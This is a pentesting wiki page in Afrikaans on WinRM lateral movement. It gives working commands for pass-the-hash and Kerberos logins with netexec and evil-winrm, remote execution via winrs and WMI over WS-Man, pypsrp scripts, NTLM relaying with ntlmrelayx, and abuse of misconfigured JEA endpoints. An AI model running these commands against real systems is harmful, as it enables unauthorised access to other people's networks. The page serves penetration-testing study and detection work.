# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM is een van die gerieflikste **lateralebewegings** -transporte in Windows-omgewings, omdat dit jou ’n afgeleë dop oor **WS-Man/HTTP(S)** gee sonder dat jy SMB-diensskeppingstruuks nodig het. As die teiken **5985/5986** beskikbaar stel en jou rekening toestemming het om afstandbestuur te gebruik, kan jy dikwels baie vinnig van “geldige aanmeldbewyse” na ’n “interaktiewe dop” beweeg.

Raadpleeg die volgende vir **protokol-/diensoptelling**, luisteraars, die aktivering van WinRM, `Invoke-Command` en algemene kliëntgebruik:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>Waarom operateurs van WinRM hou

- Gebruik **HTTP/HTTPS** in plaas van SMB/RPC, en werk dus dikwels waar uitvoering in die styl van PsExec geblokkeer word.
- Met **Kerberos** vermy dit dat herbruikbare aanmeldbewyse na die teiken gestuur word.
- Werk goed met **Windows**-, **Linux**- en **Python** -nutsmiddels (`winrs`, `evil-winrm`, `pypsrp`, `netexec`).
- Die interaktiewe PowerShell-afstandbestuurroete begin **`wsmprovhost.exe`** op die teiken onder die geverifieerde gebruiker se konteks; dit verskil operasioneel van uitvoering via ’n diens.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>Toegangsmodel en voorvereistes

In die praktyk hang suksesvolle laterale beweging via WinRM van **drie** dinge af:

1. Die teiken het ’n **WinRM-luisteraar** (`5985`/`5986`) en brandmuurreëls wat toegang toelaat.
2. Die rekening kan by die eindpunt **verifieer** .
3. Die rekening het toestemming om ’n **afstandbestuursessie te open**.

Algemene maniere om daardie toegang te verkry:

- **’n Plaaslike administrateur** op die teiken wees.
- Lidmaatskap van **Remote Management Users** op nuwer stelsels, of van **WinRMRemoteWMIUsers__** op stelsels/komponente wat steeds daardie groep erken.
- Uitdruklik gedelegeerde afstandbestuursregte via plaaslike sekuriteitsbeskrywings / veranderinge aan PowerShell-afstandbestuur-ACL’s.

As jy reeds ’n masjien met administrateurregte beheer, onthou dat jy ook **WinRM-toegang kan delegeer sonder om volle lidmaatskap van die administrateursgroep te vereis** met die tegnieke wat hier beskryf word:

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>Verifikasie-uitdagings wat tydens laterale beweging saak maak

- **Kerberos vereis ’n gasheernaam/FQDN**. As jy met ’n IP-adres koppel, val die kliënt gewoonlik terug na **NTLM/Negotiate**.
- In **werkgroep** - of kruistrouensgevalle vereis NTLM gewoonlik óf **HTTPS** óf dat die teiken by die kliënt se **TrustedHosts** gevoeg word.
- Wanneer **plaaslike rekeninge** oor Negotiate in ’n werkgroep gebruik word, kan UAC-afstandbeperkings toegang verhoed tensy die ingeboude Administrateur-rekening gebruik word of `LocalAccountTokenFilterPolicy=1` gestel word.
- PowerShell-afstandbestuur gebruik by verstek die **`HTTP/<host>` SPN**. In omgewings waar `HTTP/<host>` reeds by ’n ander diensrekening geregistreer is, kan WinRM Kerberos misluk met `0x80090322`; gebruik ’n SPN met ’n poortnommer, of skakel oor na **`WSMAN/<host>`** as daardie SPN bestaan.<sup>[[3]](#references)</sup>

As jy geldige geloofsbriewe met wagwoordbespuiting bekom, is dit dikwels die vinnigste manier om te kyk of dit toegang tot ’n dop bied om dit oor WinRM te valideer:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Laterale beweging van Linux na Windows

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>NetExec / CrackMapExec vir validering en uitvoering van ’n enkele opdrag

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>Evil-WinRM vir interaktiewe doppe

`evil-winrm` bly die gerieflikste interaktiewe opsie vanaf Linux, omdat dit **wagwoorde**, **NT-hashes**, **Kerberos-kaartjies**, **kliëntsertifikate**, lêeroordrag en laai van PowerShell/.NET in geheue ondersteun.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Kerberos-SPN-randgeval: `HTTP` teenoor `WSMAN`

Wanneer die verstek-**`HTTP/<host>`** -SPN Kerberos-foute veroorsaak, probeer eerder om ’n **`WSMAN/<host>`** -kaartjie aan te vra/te gebruik. Dit kom voor in geharde of ongewone ondernemingsopstellings waar `HTTP/<host>` reeds aan ’n ander diensrekening gekoppel is.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

Dit is ook nuttig ná misbruik van **RBCD / S4U** wanneer jy spesifiek ’n **WSMAN** -dienskaartjie vervals of aangevra het, eerder as ’n generiese `HTTP`-kaartjie.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>Sertifikaatgebaseerde verifikasie

WinRM ondersteun ook **kliëntsertifikaatverifikasie**, maar die sertifikaat moet op die teiken aan ’n **plaaslike rekening** gekoppel wees. Vanuit ’n aanvallende perspektief is dit van belang wanneer:

- jy ’n geldige kliëntsertifikaat en private sleutel gesteel/uitgevoer het wat reeds vir WinRM gekoppel is;
- jy **AD CS / Pass-the-Certificate** misbruik het om ’n sertifikaat vir ’n prinsipal te bekom en daarna na ’n ander verifikasieroete oor te skakel;
- jy in omgewings werk wat doelbewus afstandbeheer op grond van wagwoorde vermy.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

WinRM met kliëntsertifikate kom veel minder algemeen voor as verifikasie met wagwoorde/hashes/Kerberos, maar waar dit wel voorkom, kan dit ’n **wagwoordlose laterale bewegingsroete** bied wat wagwoordrotasie oorleef.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>Python / outomatisering met `pypsrp`

As jy outomatisering eerder as ’n operateursdop nodig het, bied `pypsrp` jou WinRM/PSRP vanuit Python, met ondersteuning vir **NTLM**, **sertifikaatverifikasie**, **Kerberos** en **CredSSP** .<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


As jy fyner beheer as die hoëvlak-`Client`-omhulsel nodig het, is die laervlak-`WSMan`- en `RunspacePool`-API’s nuttig vir twee algemene operateursprobleme:

- om **`WSMAN`** as die Kerberos-diens/SPN af te dwing in plaas van die verstekverwagting van `HTTP` wat deur baie PowerShell-kliënte gebruik word;
- om aan ’n **nie-verstek-PSRP-eindpunt** te koppel, soos ’n **JEA** - of pasgemaakte sessiekonfigurasie, in plaas van `Microsoft.PowerShell`.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>Pasgemaakte PSRP-eindpunte en JEA is belangrik tydens laterale beweging

Suksesvolle WinRM-verifikasie beteken **nie** altyd dat jy in die verstek, onbeperkte `Microsoft.PowerShell`-eindpunt beland nie. Volwasse omgewings kan **pasgemaakte sessiekonfigurasies** of **JEA** -eindpunte met hul eie ACL’s en uitvoeringsgedrag blootstel.<sup>[[1]](#references)</sup>

As jy reeds kode-uitvoering op ’n Windows-gasheer het en wil vasstel watter afstandbeheerkoppelvlakke beskikbaar is, lys die geregistreerde eindpunte:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

Wanneer ’n nuttige eindpunt bestaan, teiken dit uitdruklik in plaas van die verstekdop:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

Praktiese aanvallende implikasies:

- ’n **Beperkte** eindpunt kan steeds genoeg wees vir laterale beweging as dit net die regte cmdlets/funksies vir diensbeheer, lêertoegang, prosesskepping of arbitrêre .NET-/eksterne-opdraguitvoering blootstel.
- ’n **Verkeerd gekonfigureerde JEA** -rol is besonder waardevol wanneer dit gevaarlike opdragte soos `Start-Process`, breë jokertekens, skryfbare verskaffers of pasgemaakte proxy-funksies blootstel waarmee jy die bedoelde beperkings kan omseil.
- Eindpunte wat deur **RunAs-virtuele rekeninge** of **gMSA’s** ondersteun word, verander die effektiewe sekuriteitskonteks van die opdragte wat jy uitvoer. Veral ’n gMSA-ondersteunde eindpunt kan **netwerkidentiteit op die tweede sprong** bied, selfs wanneer ’n gewone WinRM-sessie die klassieke afvaardigingsprobleem sou ondervind.

Vir ’n pasgemaakte beperkte eindpunt, ondersoek die effektiewe opdrag- en skriptoestemmings afsonderlik: ’n kort `Get-Command`-lys bewys op sigself nie dat ’n bestaande `.ps1` nie kan loop nie. [JEA-rolvermoëns](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) bepaal uitdruklik watter skrippaaie aangeroep kan word; ander pasgemaakte eindpunte kan ander sessiereëls toepas. As ’n toegelate skrip ’n gestoorde `SecureString` gebruik om ’n geloofsbrief vir ’n ander gasheer te skep, gebruik ’n blob wat sonder ’n uitdruklike sleutel geskep is [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) en benodig dit gewoonlik die beskermende gebruiker- en masjienkonteks om dit te dekripteer. Gaan die skrip se ACL, toegelate aanroep, uitvoer-as-identiteit en stroomafwaartse geloofsbriefregte na voordat jy skryfbare bronkode of ’n gekopieerde blob as ’n eskalasiepad tussen gashere beskou. Moenie die beskermde waarde tydens passiewe enumerasie vertoon nie.

Vir ’n JEA-pasgemaakte funksie wat ’n lêerpad aanvaar, hersien die geregistreerde eindpunt se ACL, toegewysde rolvermoë en effektiewe uitvoer-as-identiteit saam. ’n Oproeper kan `NoLanguage` hê terwyl die funksieliggaam in die stelsel se verstektaalmodus loop; ’n virtuele rekening kan ook plaaslike administrateurregte hê. As die funksie ’n toegelate gids met ’n rou stringvoorvoegsel nagaan en later die verskafte pad lees, kan `..`-komponente buite daardie gids oplos. Die grens is die opgeloste pad onder die funksie se identiteit, nie die oproeper se taalmodus of die oënskynlike voorvoegsel nie. Bevestig die bereikbare funksie en sy finale-pad-validering voordat jy ’n leesbare `.psrc`- of `.pssc`-lêer as ’n bevinding van bevoorregte lêerlees beskou. Sien Microsoft se riglyne oor [JEA-rolvermoëns](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) en [sekuriteitsoorwegings](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations).

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Windows-eie laterale beweging met WinRM

### `winrs.exe`

`winrs.exe` is ingebou en nuttig wanneer jy **eie WinRM-opdraguitvoering** wil hê sonder om ’n interaktiewe PowerShell-afstandbeheersessie te open:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

Twee vlae is maklik om te vergeet en maak in die praktyk saak:

- `/noprofile` word dikwels vereis wanneer die afgeleë prinsipaal **nie** ’n plaaslike administrateur is nie.
- `/allowdelegate` stel die afgeleë dop in staat om jou geloofsbriewe teen ’n **derde gasheer** te gebruik (byvoorbeeld wanneer die opdrag `\\fileserver\share` benodig).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

In die praktyk lei `winrs.exe` dikwels tot ’n afgeleë prosesketting soortgelyk aan:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

Dit is die moeite werd om te onthou, want dit verskil van diensgebaseerde uitvoering en interaktiewe PSRP-sessies.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>`winrm.cmd` / WS-Man COM in plaas van PowerShell-afstandbeheer

Jy kan ook uitvoer via **WinRM-vervoer** sonder `Enter-PSSession` deur WMI-klasse oor WS-Man aan te roep. Die vervoer bly dus WinRM, terwyl die afgeleë uitvoeringsprimitief **WMI `Win32_Process.Create`** word:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

Daardie benadering is nuttig wanneer:

- PowerShell-logging streng gemonitor word.
- Jy **WinRM-vervoer** wil gebruik, maar nie ’n klassieke PS-afstandbestuurwerkvloei nie.
- Jy pasgemaakte nutsgoed rondom die **`WSMan.Automation`** -COM-objek bou of gebruik.

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>NTLM-aflos na WinRM (WS-Man)

Wanneer SMB-aflos deur ondertekening geblokkeer word en LDAP-aflos beperk word, kan **WS-Man/WinRM** steeds ’n aantreklike aflosteiken wees. Moderne `ntlmrelayx.py` sluit **WinRM-aflosbedieners** in en kan na **`wsman://`** - of **`winrms://`** -teikens aflos.

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

Twee praktiese opmerkings:

- Afloëring is die nuttigste wanneer die teiken **NTLM** aanvaar en die afgeloste sekuriteitsprinsipaal toegelaat word om WinRM te gebruik.
- Onlangse Impacket-kode hanteer spesifiek **`WSMANIDENTIFY: unauthenticated`** -versoeke sodat `Test-WSMan`-agtige navrae nie die aflosvloei ontwrig nie.

Vir meerhopbeperkings nadat jy ’n eerste WinRM-sessie verkry het, kyk na:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>OPSEC- en opsporingsaantekeninge

- **Interaktiewe PowerShell-afstandbestuur** skep gewoonlik **`wsmprovhost.exe`** op die teiken.
- **`winrs.exe`** skep gewoonlik **`winrshost.exe`** en daarna die aangevraagde kinderproses.
- Pasgemaakte **JEA** -eindpunte kan aksies uitvoer as **`WinRM_VA_*`** -virtuele rekeninge of as ’n opgestelde **gMSA**, wat sowel telemetrie as tweedewargedrag verander in vergelyking met ’n gewone dop in ’n gebruiker se konteks.<sup>[[1]](#references)</sup>
- Verwag **netwerkaanmelding** -telemetrie, WinRM-diensgebeurtenisse en PowerShell-operasionele-/skripblok-logging as jy PSRP eerder as rou `cmd.exe` gebruik.
- As jy net ’n enkele opdrag nodig het, kan `winrs.exe` of eenmalige WinRM-uitvoering stiller wees as ’n langdurige interaktiewe afstandbestuursessie.
- As Kerberos beskikbaar is, verkies **FQDN + Kerberos** bo IP + NTLM om sowel vertrouensprobleme as ongemaklike veranderinge aan die kliëntkant se `TrustedHosts` te beperk.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft: JEA-sekuriteitsoorwegings](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [pypsrp README](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: Fout `0x80090322` wanneer PowerShell via WinRM aan ’n afstandbediener koppel](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
